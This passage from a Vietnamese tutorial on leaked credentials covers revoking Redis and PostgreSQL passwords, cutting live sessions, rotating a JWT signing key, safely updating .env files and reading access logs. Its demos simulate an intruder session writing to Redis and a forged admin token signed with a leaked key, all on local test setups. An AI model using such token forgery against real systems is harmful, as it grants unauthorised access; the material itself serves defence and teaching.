  await admin.send(&#96;AUTH &#36;{adminPw}&#96;);
  await admin.send(&#96;ACL SETUSER app on &gt;&#36;{oldPw} ~* +@all&#96;);

  const thief = await connect(); opened.push(thief);
  await thief.send(&#96;AUTH app &#36;{oldPw}&#96;); // kẻ lạ đã đăng nhập từ trước
  console.log(&#96;0. phiên của kẻ lạ, PING        : &#36;{await thief.send('PING')}&#96;);

  await admin.send(&#96;ACL SETUSER app &lt;&#36;{oldPw} &gt;&#36;{newPw}&#96;);
  console.log('1. đã đổi mật khẩu (gỡ cũ, thêm mới)');
  console.log(&#96;   đăng nhập MỚI bằng mk cũ     : &#36;{await login(oldPw)}&#96;);
  console.log(&#96;   phiên CŨ ghi dữ liệu         : &#36;{await thief.send('SET hacked yes')}&#96;);

  const killed = await admin.send('CLIENT KILL USER app');
  console.log(&#96;2. CLIENT KILL USER app         : cắt &#36;{killed.slice(1)} phiên&#96;);
  console.log(&#96;   phiên CŨ ghi tiếp            : &#36;{await thief.send('SET hacked again')}&#96;);
  console.log(&#96;   ứng dụng dùng mật khẩu mới   : &#36;{await login(newPw)}&#96;);
  console.log(&#96;   dữ liệu kẻ lạ ghi vẫn còn    : GET hacked → &#36;{(await admin.send('GET hacked')) === '$3' ? 'còn (3 byte)' : 'không'}&#96;);
} finally {
  opened.forEach((c) =&gt; c.close());
  server.kill('SIGTERM');
}</code></pre>
<pre><code class="language-bash">node dso25/02-phien-cu.mjs</code></pre>
<div class="out">0. phiên của kẻ lạ, PING        : +PONG
1. đã đổi mật khẩu (gỡ cũ, thêm mới)
   đăng nhập MỚI bằng mk cũ     : bị từ chối (WRONGPASS)
   phiên CŨ ghi dữ liệu         : +OK
2. CLIENT KILL USER app         : cắt 1 phiên
   phiên CŨ ghi tiếp            : (kết nối đã bị đóng)
   ứng dụng dùng mật khẩu mới   : vào được
   dữ liệu kẻ lạ ghi vẫn còn    : GET hacked → còn (3 byte)</div>
<p>Hai điều rút ra. Một: sau khi đổi mật khẩu, đăng nhập mới bị từ chối nhưng phiên cũ <strong>vẫn ghi được</strong>, cho tới khi <code>CLIENT KILL USER app</code> cắt nó. Hai: cắt phiên không xoá thứ kẻ lạ đã ghi. Thu hồi chỉ chặn việc tiếp theo, không quay ngược việc đã làm.</p>
<h4>Redis: gỡ đúng mật khẩu cũ, rồi lưu bền</h4>
<p>Có hai cái bẫy. <strong>Một:</strong> <code>&gt;mật_khẩu_mới</code> chỉ <em>thêm</em> một mật khẩu; một user Redis có thể có nhiều mật khẩu, nên cái đã lộ vẫn đăng nhập được. Phải gỡ nó bằng <code>&lt;mật_khẩu_cũ</code>, hoặc <code>resetpass</code> (xoá mọi mật khẩu) rồi đặt mới. <strong>Hai:</strong> <code>ACL SETUSER</code> và <code>CONFIG SET requirepass</code> chỉ đổi <em>trong bộ nhớ</em>. Redis khởi động lại sẽ đọc lại tệp cũ, và mật khẩu đã lộ <strong>sống lại</strong>. Giống bạn thay ổ khoá nhưng bản vẽ của toà nhà vẫn ghi ổ cũ: lần sửa nhà sau, thợ lắp lại đúng ổ đó.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Đổi trong bộ nhớ</span><span class="lz-d">Thêm mới và gỡ cũ. Có hiệu lực ngay cho lượt đăng nhập sau.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Cắt phiên</span><span class="lz-d">CLIENT KILL USER cho các kết nối đã mở.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Lưu bền</span><span class="lz-d">Ghi vào đúng nơi Redis đọc lúc khởi động.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Kiểm lại</span><span class="lz-d">Khởi động lại khi được phép, thử mật khẩu cũ: phải bị từ chối.</span></div></div>
<p>Gõ trong <code>redis-cli</code> đã đăng nhập bằng tài khoản quản trị, không đặt mật khẩu lên dòng lệnh shell. Chọn <em>một</em> cách đổi và <em>một</em> cách lưu:</p>
<pre><code class="language-text"><span class="tok-comment"># cách 1: biết mật khẩu cũ, gỡ đúng nó và thêm mới</span>
ACL SETUSER app &lt;OLD_PASSWORD &gt;NEW_PASSWORD
<span class="tok-comment"># cách 2: xoá MỌI mật khẩu của user rồi đặt mới</span>
ACL SETUSER app resetpass &gt;NEW_PASSWORD
<span class="tok-comment"># nếu dùng requirepass (user default): lệnh này thay mật khẩu</span>
CONFIG SET requirepass NEW_PASSWORD

<span class="tok-comment"># lưu, khi dùng aclfile</span>
ACL SAVE
<span class="tok-comment"># lưu, khi cấu hình nằm trong redis.conf</span>
CONFIG REWRITE</code></pre>
<table><thead><tr><th>Redis đang lấy mật khẩu từ đâu</th><th>Lưu bền bằng</th></tr></thead><tbody>
<tr><td>Tệp ACL riêng (cấu hình có dòng <code>aclfile</code>)</td><td><code>ACL SAVE</code>. <code>CONFIG REWRITE</code> không ghi tệp ACL.</td></tr>
<tr><td><code>redis.conf</code> (dòng <code>requirepass</code> hoặc <code>user</code>), không dùng <code>aclfile</code></td><td><code>CONFIG REWRITE</code>, hoặc tự sửa tệp</td></tr>
<tr><td>Cờ <code>--requirepass</code> trong lệnh khởi động hay docker compose, biến môi trường</td><td>Sửa tệp compose hoặc tệp env rồi tạo lại container. Chạy không có tệp cấu hình thì <code>CONFIG REWRITE</code> báo lỗi.</td></tr>
</tbody></table>
<div class="callout warn"><p><strong>Kiểm lại:</strong> sau khi lưu, mở tệp xem nó đã đổi; khi được phép khởi động lại, đăng nhập thử bằng mật khẩu cũ (phải nhận <code>WRONGPASS</code>) và mật khẩu mới (phải vào được). Người soạn đã chạy thử trên Redis 8.2.2 tạm: đổi mà không lưu rồi khởi động lại thì mật khẩu cũ vào được trở lại; sau <code>ACL SAVE</code> hoặc <code>CONFIG REWRITE</code> thì không. Trường hợp docker compose chưa chạy thử.</p></div>
<h4>PostgreSQL</h4>
<p>PostgreSQL cũng cần bước cắt phiên. <strong>Lấy bằng chứng trước, cắt sau</strong>: danh sách phiên cho biết kẻ lạ đến từ địa chỉ nào, cắt rồi thì dòng đó biến mất.</p>
<pre><code class="language-sql">-- trong psql, bằng tài khoản quản trị
-- 1) đổi mật khẩu mà không gõ chữ rõ vào câu lệnh
&#92;password app
-- 2) ghi lại ai đang kết nối bằng role đó
SELECT pid, client_addr, backend_start, state, left(query, 80)
FROM pg_stat_activity WHERE usename = 'app';
-- 3) cắt các phiên đó
SELECT pg_terminate_backend(pid)
FROM pg_stat_activity WHERE usename = 'app' AND pid <> pg_backend_pid();</code></pre>
<p><strong>Kiểm <code>pg_hba.conf</code> trước.</strong> Tệp này quyết định mỗi đường vào có hỏi mật khẩu không; dòng khớp <em>đầu tiên</em> được dùng. Nếu đường bạn thử là <code>trust</code> (hay gặp ở cài đặt local) thì máy chủ không hỏi, mật khẩu nào cũng vào được, và phép thử "mật khẩu cũ thất bại" vô nghĩa. Nếu chính đường từ mạng đang là <code>trust</code> thì đổi mật khẩu cũng không chặn được ai.</p>
<pre><code class="language-sql">-- bằng tài khoản quản trị: xem tệp ở đâu và từng dòng dùng cách xác thực gì
SHOW hba_file;
SELECT line_number, type, database, user_name, address, auth_method
FROM pg_hba_file_rules ORDER BY line_number;</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không khởi tạo được cụm PostgreSQL tạm) — trên máy bạn, cần thấy:</strong> mở sẵn một phiên <code>psql</code> bằng role <code>app</code> trên CSDL thử, làm ba bước trên từ phiên quản trị, rồi gõ một câu <code>SELECT 1;</code> ở phiên cũ. <strong>Đạt khi:</strong> phiên cũ báo kết nối đã bị cắt, và đăng nhập mới bằng mật khẩu cũ thất bại <em>khi thử qua đường có xác thực mật khẩu</em> (<code>scram-sha-256</code>), ví dụ <code>psql -h 127.0.0.1 -U app -d TÊN_CSDL -W</code> khớp một dòng <code>scram-sha-256</code>. Theo tài liệu PostgreSQL, gọi <code>pg_terminate_backend</code> cần quyền phù hợp (superuser, thành viên của role bị cắt, hoặc <code>pg_signal_backend</code>). Tài liệu <code>ALTER ROLE</code> khuyên dùng <code>&#92;password</code> vì mật khẩu chữ rõ có thể nằm lại trong lịch sử lệnh hoặc log máy chủ.</p></div>
<p>Sau khi cắt, <em>ứng dụng của chính bạn</em> cũng mất kết nối nếu nó dùng role đó. Pool (nhóm kết nối giữ sẵn) phải được nạp mật khẩu mới rồi khởi động lại. Tốt hơn nữa: mỗi dịch vụ một role riêng, để cắt cái này không kéo theo cái kia.</p>

<h3>Demo 3 (việc 2): khoá ký token đã lộ thì không có giai đoạn chuyển tiếp</h3>
<p><strong>JWT</strong> là token (thẻ đăng nhập) được máy chủ ký bằng một khoá. Ai cầm khoá ký thì <em>tự làm được thẻ</em>, ghi tên ai và quyền gì tuỳ ý. Khi xoay định kỳ, backend thường nhận cả khoá mới (v2) lẫn khoá cũ (v1) một thời gian. <code>kid</code> là mã khoá ghi trong đầu token để backend biết tra khoá nào.</p>
<p>📄 <code>dso25/03-khoa-ky.mjs</code></p>
<pre><code class="language-javascript">// Xoay khoá ký token: lịch định kỳ thì giữ khoá cũ một lúc, ĐÃ LỘ thì không.
import crypto from 'node:crypto';

const b64 = (o) =&gt; Buffer.from(JSON.stringify(o)).toString('base64url');
const hmac = (data, key) =&gt; crypto.createHmac('sha256', key).update(data).digest('base64url');

function sign(payload, kid, key) {
  const body = &#96;&#36;{b64({ alg: 'HS256', kid })}.&#36;{b64(payload)}&#96;;
  return &#96;&#36;{body}.&#36;{hmac(body, key)}&#96;;
}
function verify(token, ring) {
  const [h, p, sig] = token.split('.');
  const { kid } = JSON.parse(Buffer.from(h, 'base64url'));
  const key = ring.get(kid); // chỉ tra trong vòng khoá của server
  if (!key) return &#96;401 (không còn khoá &#36;{kid})&#96;;
  const good = hmac(&#96;&#36;{h}.&#36;{p}&#96;, key);
  if (sig.length !== good.length || !crypto.timingSafeEqual(Buffer.from(sig), Buffer.from(good))) return '401 (sai chữ ký)';
  const claims = JSON.parse(Buffer.from(p, 'base64url'));
  return &#96;200 role=&#36;{claims.role}&#96;;
}

const v1 = crypto.randomBytes(32);
const v2 = crypto.randomBytes(32);

const userToken = sign({ sub: 'sv001', role: 'student' }, 'v1', v1);   // cấp trước khi lộ
const forged = sign({ sub: 'sv001', role: 'admin' }, 'v1', v1);        // kẻ cầm khoá v1 tự ký

const rings = {
  'xoay định kỳ (nhận v2 và v1)': new Map([['v2', v2], ['v1', v1]]),
  'xoay vì LỘ (chỉ nhận v2)': new Map([['v2', v2]]),
};
for (const [name, ring] of Object.entries(rings)) {
  console.log(name);
  console.log(&#96;  token thật cấp trước đó : &#36;{verify(userToken, ring)}&#96;);
  console.log(&#96;  token giả ký bằng v1    : &#36;{verify(forged, ring)}&#96;);
  console.log(&#96;  token đăng nhập lại (v2): &#36;{verify(sign({ sub: 'sv001', role: 'student' }, 'v2', v2), ring)}&#96;);
}</code></pre>
<pre><code class="language-bash">node dso25/03-khoa-ky.mjs</code></pre>
<div class="out">xoay định kỳ (nhận v2 và v1)
  token thật cấp trước đó : 200 role=student
  token giả ký bằng v1    : 200 role=admin
  token đăng nhập lại (v2): 200 role=student
xoay vì LỘ (chỉ nhận v2)
  token thật cấp trước đó : 401 (không còn khoá v1)
  token giả ký bằng v1    : 401 (không còn khoá v1)
  token đăng nhập lại (v2): 200 role=student</div>
<p>Dòng thứ hai là điều cần nhớ: giữ v1 "cho êm" nghĩa là token giả mang quyền <code>admin</code> vẫn được <code>200</code>. Khi lộ, bỏ v1 ngay và chấp nhận mọi người phải đăng nhập lại. Nhớ thêm: nếu backend cấp refresh token (thẻ dài hạn để xin thẻ mới), hãy rà và thu hồi cả chúng, vì kẻ cầm token giả có thể đã đổi lấy phiên hợp lệ.</p>
<div class="callout danger"><p><strong>Sự cố thật — Storm-0558, 2023.</strong> Theo <a href="https://www.microsoft.com/en-us/security/blog/2023/07/14/analysis-of-storm-0558-techniques-for-unauthorized-email-access/" target="_blank" rel="noopener">bài phân tích của Microsoft ngày 14/07/2023</a>: một nhóm tấn công lấy được một khoá ký của tài khoản Microsoft cá nhân (MSA) và dùng nó tự làm token; một lỗi kiểm tra khiến khoá đó được tin cả cho token Azure AD. Từ 15/05/2023 chúng đọc thư của khoảng 25 tổ chức. Ngày 16/06 Microsoft được một khách hàng báo về truy cập dữ liệu bất thường. Microsoft đã vô hiệu mọi khoá ký MSA còn hiệu lực lúc xảy ra sự cố. <strong>Bài học:</strong> lộ khoá ký thì phải huỷ khoá; mỗi khoá chỉ được tin đúng phạm vi của nó; và cần nhật ký đủ để nhận ra việc bất thường.</p></div>

<h3>Demo 4 (việc 2 và 3): đưa khoá mới vào ứng dụng mà không rải thêm bản sao</h3>
<p>Lúc vội, người ta hay làm lộ lần hai: dán khoá mới vào dòng lệnh (nằm lại trong lịch sử shell), hoặc tạo <code>.env.bak</code> (thêm một bản sao). Script dưới nhận giá trị qua <strong>stdin</strong> (đầu vào chuẩn), thay đúng một dòng, giữ quyền chỉ chủ đọc, và chỉ in <strong>fingerprint</strong> (dấu vân tay: vài ký tự đầu của mã băm SHA-256).</p>
<p>📄 <code>dso25/doi-env.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Dùng: ./doi-env.sh TEN_BIEN duong/dan/.env     (giá trị mới đọc từ stdin)
set -euo pipefail
name=$1
file=$2
[[ $name =~ ^[A-Z][A-Z0-9_]*$ ]] || { echo "tên biến không hợp lệ" &gt;&amp;2; exit 2; }
IFS= read -rs value
[[ -n $value ]] || { echo "giá trị rỗng, không đổi gì" &gt;&amp;2; exit 2; }
grep -q "^&#36;{name}=" "$file" || { echo "không thấy &#36;{name} trong &#36;{file}" &gt;&amp;2; exit 3; }
umask 077                              # tệp tạm chỉ chủ đọc được
tmp=$(mktemp "&#36;{file}.XXXXXX")
trap 'rm -f "$tmp"' EXIT
NAME=$name VALUE=$value awk '
  index($0, ENVIRON["NAME"] "=") == 1 { print ENVIRON["NAME"] "=" ENVIRON["VALUE"]; next }
  { print }' "$file" &gt; "$tmp"
mv "$tmp" "$file"                      # thay một lần, không để tệp dở dang
fp=$(printf %s "$value" | openssl dgst -sha256 -r | cut -c1-12)
echo "đã đổi &#36;{name}; vân tay giá trị mới: &#36;{fp}"</code></pre>
<p>📄 <code>dso25/04-doi-env.sh</code> — thử trên tệp env giả, gồm cả hai ca phải từ chối:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Thử doi-env.sh trên một tệp env GIẢ trong thư mục tạm
set -euo pipefail
here=$(cd "$(dirname "$0")" &amp;&amp; pwd)
dir=tmp/dso25/env
rm -rf "$dir"; mkdir -p "$dir"
printf 'PORT=4000&#92;nSTORAGE_KEY=lfst_%s&#92;nSTORAGE_KEY_REGION=auto&#92;n' "$(openssl rand -hex 18)" &gt; "$dir/.env"
chmod 600 "$dir/.env"
new="lfst_$(openssl rand -hex 18)"     # trong đời thật: dán từ nhà cung cấp
printf '%s&#92;n' "$new" | "$here/doi-env.sh" STORAGE_KEY "$dir/.env"
printf '%s&#92;n' "$new" | "$here/doi-env.sh" NO_SUCH_KEY "$dir/.env" || echo "mã thoát $?"
printf '&#92;n' | "$here/doi-env.sh" STORAGE_KEY "$dir/.env" || echo "mã thoát $?"
sed 's/lfst_.*/lfst_****/' "$dir/.env"
# shellcheck disable=SC2012
ls -l "$dir/.env" | cut -c1-10
echo "tệp tạm còn sót: $(find "$dir" -name '.env.*' | wc -l | tr -d ' ')"
rm -rf "$dir"</code></pre>
<pre><code class="language-bash">chmod +x dso25/doi-env.sh dso25/04-doi-env.sh
shellcheck dso25/doi-env.sh dso25/04-doi-env.sh && ./dso25/04-doi-env.sh</code></pre>
<div class="out">đã đổi STORAGE_KEY; vân tay giá trị mới: f79de660fbcf
không thấy NO_SUCH_KEY trong tmp/dso25/env/.env
mã thoát 3
giá trị rỗng, không đổi gì
mã thoát 2
PORT=4000
STORAGE_KEY=lfst_****
STORAGE_KEY_REGION=auto
-rw-------
tệp tạm còn sót: 0</div>
<p><strong>Dùng thật</strong> thì chạy script <em>không có pipe</em>, từ thư mục chứa tệp <code>.env</code> cần đổi (sửa hai đường dẫn cho đúng máy bạn):</p>
<pre><code class="language-bash">./dso25/doi-env.sh STORAGE_KEY .env</code></pre>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Chạy lệnh</span><span class="lz-d">Con trỏ đứng chờ, không có lời nhắc nào. Đó là bình thường.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Dán khoá mới</span><span class="lz-d">Màn hình không hiện gì (<code>read -s</code>). Đừng dán lần hai.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Enter</span><span class="lz-d">Script in vân tay; so với vân tay bạn mong đợi.</span></div></div>
<div class="callout danger"><p><strong>Không dùng <code>echo</code> hay <code>printf</code> với giá trị thật.</strong> Gõ <code>echo KHOÁ_THẬT | ./dso25/doi-env.sh …</code> là khoá mới nằm ngay trong lịch sử shell, tức lộ lần hai. <code>04-doi-env.sh</code> dùng <code>printf</code> chỉ vì khoá ở đó là giả, sinh trong biến của script, để bài thử chạy không cần người gõ. Lỡ gõ khoá thật vào lệnh thì coi khoá đó đã lộ và cấp khoá khác.</p></div>
<p>Chỉ dùng vân tay cho khoá <em>ngẫu nhiên dài</em>. Mật khẩu ngắn do người đặt có thể bị đoán ngược từ mã băm. Trên máy chủ chạy Docker Compose, container phải được <strong>tạo lại</strong> thì mới nhận biến mới:</p>
<pre><code class="language-bash">docker compose up -d --force-recreate backend
<span class="tok-comment"># so vân tay của giá trị trong container với vân tay script vừa in</span>
docker compose exec backend sh -c 'printf %s "$STORAGE_KEY" | sha256sum | cut -c1-12'</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker) — trên máy bạn, cần thấy:</strong> dòng thứ hai in ra đúng 12 ký tự mà <code>doi-env.sh</code> đã in. <strong>Đạt khi:</strong> hai vân tay trùng, và một lời gọi thật của ứng dụng tới dịch vụ đó thành công. Lệnh giả định dịch vụ tên <code>backend</code> nạp biến từ tệp env và ảnh có <code>sha256sum</code>.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tôi sửa .env rồi docker compose restart, xong."</strong> Theo tài liệu Docker, <code>restart</code> không áp thay đổi cấu hình, kể cả biến môi trường. Container chạy lại với <em>khoá cũ</em>. Nếu khoá cũ đã thu hồi, ứng dụng lỗi và bạn tưởng khoá mới hỏng; nếu chưa thu hồi, mọi thứ "vẫn chạy" và bạn tưởng đã đổi xong. Cách tránh: tạo lại container, rồi kiểm vân tay <em>bên trong</em> nó. Nhớ cả worker, cron và máy khác đang giữ bản khoá cũ.</p></div>

<h3>Kiểm nhật ký sử dụng: khoá đã bị dùng chưa?</h3>
<p>Thu hồi xong chưa biết được thiệt hại. <strong>Access log</strong> (nhật ký truy cập) giống sổ ra vào ở cổng: ai, lúc nào, làm gì. Hỏi đúng năm câu:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Cửa sổ lộ từ đâu tới đâu?</div><div class="lz-nsub">Từ giờ commit hay giờ đăng, không phải giờ phát hiện, tới giờ thu hồi.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Nguồn nào không phải của mình?</div><div class="lz-nsub">Địa chỉ IP, user agent (tên chương trình gọi) lạ.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chỉ đọc hay đã ghi, xoá, tạo mới?</div><div class="lz-nsub">Quyết định mức nghiêm trọng và việc khôi phục.</div></div></div><div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Sau khi thu hồi còn ai vào được?</div><div class="lz-nsub">Có tức là thu hồi chưa ăn, hoặc còn khoá khác.</div></div></div><div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Nhật ký có phủ hết cửa sổ không?</div><div class="lz-nsub">Không phủ thì không được kết luận "an toàn".</div></div></div></div>
<h4>Đổi mọi mốc về UTC trước khi đọc log</h4>
<p>Người báo thường ghi giờ địa phương, còn log máy chủ và nhà cung cấp hay ghi UTC (đuôi <code>Z</code>). Đem "10:00" trong tin báo lọc thẳng vào log UTC là bắt đầu từ 17:00 giờ VN: <strong>bỏ sót 7 giờ đầu</strong>, đúng lúc kẻ lạ có thể đã vào.</p>
<table><thead><tr><th>Mốc trong tin báo (giờ VN)</th><th>Dùng để lọc log UTC</th></tr></thead><tbody>
<tr><td>10:00 đẩy commit</td><td>03:00Z</td></tr>
<tr><td>11:08 phát hiện</td><td>04:08Z</td></tr>
<tr><td>06:30 ngày 08/12</td><td>23:30Z ngày <strong>07/12</strong> (lùi cả ngày)</td></tr>
</tbody></table>
<p>Đổi bằng máy cho khỏi nhẩm sai. Lệnh sau in <code>2026-12-08T03:00:00.000Z</code>:</p>
<pre><code class="language-bash">node -e "console.log(new Date('2026-12-08T10:00:00+07:00').toISOString())"</code></pre>
<p>Mỗi nguồn log có thể dùng múi giờ riêng, nên xem đuôi hoặc cài đặt của từng nguồn trước. <code>doc-nhat-ky.mjs</code> so mốc giờ như <em>chuỗi chữ</em>, nên phải đưa mốc dạng UTC đuôi <code>Z</code>, đừng đưa <code>+07:00</code>. Còn <code>--leaked …10:00:00Z</code> trong demo dưới là đồng hồ giả của riêng demo, đã là UTC; nó không phải mốc 10:00 giờ VN trong tin báo mẫu.</p>
<p>📄 <code>dso25/doc-nhat-ky.mjs</code> — đọc nhật ký dạng mỗi dòng một JSON và trả lời năm câu đó:</p>
<pre><code class="language-javascript">// Dùng: node doc-nhat-ky.mjs &lt;tệp.jsonl&gt; &lt;mã khoá&gt; --leaked &lt;ISO&gt; --revoked &lt;ISO&gt; --known &lt;ip,ip&gt;
import fs from 'node:fs';
import { parseArgs } from 'node:util';

const { values, positionals } = parseArgs({
  allowPositionals: true,
  options: { leaked: { type: 'string' }, revoked: { type: 'string' }, known: { type: 'string' } },
});
const [file, keyId] = positionals;
const known = new Set(values.known.split(','));
const rows = fs.readFileSync(file, 'utf8').trim().split('&#92;n').map((l) =&gt; JSON.parse(l));
const hm = (t) =&gt; t.slice(11, 16);

// Lọc theo THỜI GIAN từ lúc lộ, không theo lúc bạn phát hiện
const window = rows.filter((r) =&gt; r.keyId === keyId &amp;&amp; r.time &gt;= values.leaked);
const ok = window.filter((r) =&gt; r.status === 200);
const suspicious = ok.filter((r) =&gt; !known.has(r.ip));
const after = window.filter((r) =&gt; r.time &gt;= values.revoked &amp;&amp; r.status !== 401);

console.log(&#96;cửa sổ lộ: &#36;{hm(values.leaked)} → &#36;{hm(values.revoked)} (UTC); &#36;{ok.length} lượt thành công bằng &#36;{keyId}&#96;);
for (const r of suspicious) console.log(&#96;  LẠ  &#36;{hm(r.time)} &#36;{r.ip} &#36;{r.method.padEnd(6)} &#36;{r.path}  [&#36;{r.agent}]&#96;);
const writes = suspicious.filter((r) =&gt; r.method !== 'GET');
console.log(&#96;nguồn lạ: &#36;{new Set(suspicious.map((r) =&gt; r.ip)).size} · lượt đọc: &#36;{suspicious.length - writes.length} · lượt ghi/xoá: &#36;{writes.length}&#96;);
console.log(&#96;sau khi thu hồi còn lượt không bị 401: &#36;{after.length}&#96;);

const partial = rows[0].time &gt; values.leaked;
if (suspicious.length &gt; 0) {
  console.log('KẾT LUẬN: khoá ĐÃ bị người khác dùng → mở sự cố dữ liệu, không chỉ đổi khoá');
} else if (partial) {
  console.log(&#96;KẾT LUẬN: nhật ký bắt đầu &#36;{hm(rows[0].time)}, muộn hơn lúc lộ → KHÔNG loại trừ được việc đã bị dùng&#96;);
} else {
  console.log('KẾT LUẬN: nhật ký phủ hết cửa sổ và không thấy nguồn lạ');
}</code></pre>
<p>📄 <code>dso25/05-nhat-ky.mjs</code> — tạo một buổi sáng có cả lượt gọi hợp lệ, lượt lập trình viên thử ở nhà, và một kẻ lạ. Đồng hồ trong nhật ký là giả để bạn ra đúng kết quả này.</p>
<pre><code class="language-javascript">// Sinh nhật ký một ngày bằng nhà cung cấp tự viết, rồi gọi công cụ đọc nhật ký.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { startProvider } from './nha-cung-cap.mjs';

const p = await startProvider(20361);
fs.mkdirSync('tmp/dso25', { recursive: true });
try {
  const key = p.createKey('key-A');
  const app = (path, method = 'GET') =&gt; p.call(key, { path, method });
  const home = (path) =&gt; p.call(key, { path, ip: '203.0.113.55', agent: 'node' });
  const thief = (path, method = 'GET') =&gt; p.call(key, { path, method, ip: '198.51.100.77', agent: 'python-requests/2.32' });

  p.at('08:05'); await app('/files/avatar-1.png');
  p.at('09:10'); await app('/files/report.pdf', 'PUT');
  p.at('09:40'); await home('/files'); // lập trình viên thử ở nhà
  // 10:00 commit chứa khoá được đẩy lên
  p.at('10:07'); await thief('/files');
  p.at('10:08'); await thief('/files/report.pdf');
  p.at('10:30'); await app('/files/avatar-2.png');
  p.at('10:41'); await thief('/files/report.pdf', 'DELETE');
  p.at('11:15'); p.revoke(key);
  p.at('11:20'); await thief('/files');
  p.at('11:21'); await app('/files');

  fs.writeFileSync('tmp/dso25/access.jsonl', p.log.map((e) =&gt; JSON.stringify(e)).join('&#92;n') + '&#92;n');
} finally {
  p.close();
}

const read = (extra) =&gt; execFileSync('node', [&#96;&#36;{import.meta.dirname}/doc-nhat-ky.mjs&#96;, 'tmp/dso25/access.jsonl', ...extra], { encoding: 'utf8' });
const args = ['key-A', '--leaked', '2026-12-07T10:00:00Z', '--revoked', '2026-12-07T11:15:00Z', '--known', '203.0.113.10'];
process.stdout.write(read(args));

// Cùng câu hỏi, nhưng nhà cung cấp chỉ giữ nhật ký từ 10:50
const all = fs.readFileSync('tmp/dso25/access.jsonl', 'utf8').trim().split('&#92;n');
fs.writeFileSync('tmp/dso25/access-cut.jsonl', all.filter((l) =&gt; JSON.parse(l).time &gt;= '2026-12-07T10:50').join('&#92;n') + '&#92;n');
console.log('&#92;n--- nhật ký đã bị xoá phần trước 10:50 ---');
process.stdout.write(execFileSync('node', [&#96;&#36;{import.meta.dirname}/doc-nhat-ky.mjs&#96;, 'tmp/dso25/access-cut.jsonl', ...args], { encoding: 'utf8' }));</code></pre>
<pre><code class="language-bash">node dso25/05-nhat-ky.mjs</code></pre>
<div class="out">cửa sổ lộ: 10:00 → 11:15 (UTC); 4 lượt thành công bằng key-A
  LẠ  10:07 198.51.100.77 GET    /files  [python-requests/2.32]
  LẠ  10:08 198.51.100.77 GET    /files/report.pdf  [python-requests/2.32]
  LẠ  10:41 198.51.100.77 DELETE /files/report.pdf  [python-requests/2.32]
nguồn lạ: 1 · lượt đọc: 2 · lượt ghi/xoá: 1
sau khi thu hồi còn lượt không bị 401: 0
KẾT LUẬN: khoá ĐÃ bị người khác dùng → mở sự cố dữ liệu, không chỉ đổi khoá

--- nhật ký đã bị xoá phần trước 10:50 ---
cửa sổ lộ: 10:00 → 11:15 (UTC); 0 lượt thành công bằng key-A
nguồn lạ: 0 · lượt đọc: 0 · lượt ghi/xoá: 0
sau khi thu hồi còn lượt không bị 401: 0
KẾT LUẬN: nhật ký bắt đầu 11:20, muộn hơn lúc lộ → KHÔNG loại trừ được việc đã bị dùng</div>
<p>Phần trên: khoá đã bị người khác dùng, có một lệnh <code>DELETE</code>. Việc không còn là "đổi khoá" mà là <strong>sự cố dữ liệu</strong>: khôi phục tệp, xác định tệp nào đã bị đọc, báo người phụ trách và khách hàng theo quy định của dự án. Phần dưới cùng một sự cố, nhưng nhật ký đầu buổi đã mất: công cụ không thấy lượt lạ nào, và vẫn <strong>không</strong> được phép nói là an toàn.</p>
<p>Nhật ký thật nằm ở đâu tuỳ loại khoá:</p>
<table><thead><tr><th>Bí mật</th><th>Nơi tìm dấu vết</th><th>Giới hạn cần biết</th></tr></thead><tbody>
<tr><td>Khoá của nhà cung cấp</td><td>Audit log, access log, trang sử dụng/hoá đơn của họ</td><td>Có thể phải bật trước; thời gian lưu tuỳ gói</td></tr>
<tr><td>Token GitHub của tổ chức</td><td>Audit log của tổ chức (chủ tổ chức xem)</td><td>Web: sự kiện 180 ngày, <strong>không gồm</strong> sự kiện Git và không mặc nhiên đủ lượt gọi API (đọc dưới bảng)</td></tr>
<tr><td>Mật khẩu CSDL</td><td>Log PostgreSQL, <code>pg_stat_activity</code></td><td>Không bật <code>log_connections</code> từ trước thì không có lịch sử đăng nhập thành công</td></tr>
<tr><td>Khoá SSH</td><td>Log của <code>sshd</code> trên máy chủ</td><td>Người đã vào bằng quyền cao có thể sửa log; nên đẩy log ra nơi khác</td></tr>
</tbody></table>
<div class="callout danger"><p><strong>Token GitHub: "180 ngày" không có nghĩa là mọi lượt dùng token đều xem lại được.</strong> Theo <a href="https://docs.github.com/en/enterprise-cloud@latest/organizations/keeping-your-organization-secure/managing-security-settings-for-your-organization/reviewing-the-audit-log-for-your-organization" target="_blank" rel="noopener">tài liệu audit log (bản Enterprise Cloud)</a> và <a href="https://docs.github.com/en/organizations/keeping-your-organization-secure/managing-security-settings-for-your-organization/identifying-audit-log-events-performed-by-an-access-token" target="_blank" rel="noopener">trang tìm sự kiện theo token</a>:</p>
<ul><li><strong>Sự kiện Git</strong> (clone, fetch, push) không hiện trong audit log trên web. Chỉ lấy được qua export (dạng JSON) hoặc API, và chỉ được lưu <strong>7 ngày</strong>. REST API của audit log cần GitHub Enterprise Cloud.</li>
<li><strong>Lượt gọi API</strong> không mặc nhiên được ghi đủ: phải bật ghi sự kiện API request cho audit log streaming ở cấp enterprise; luồng chỉ có dữ liệu từ lúc bật, và chỉ gồm một số endpoint liên quan bảo mật.</li>
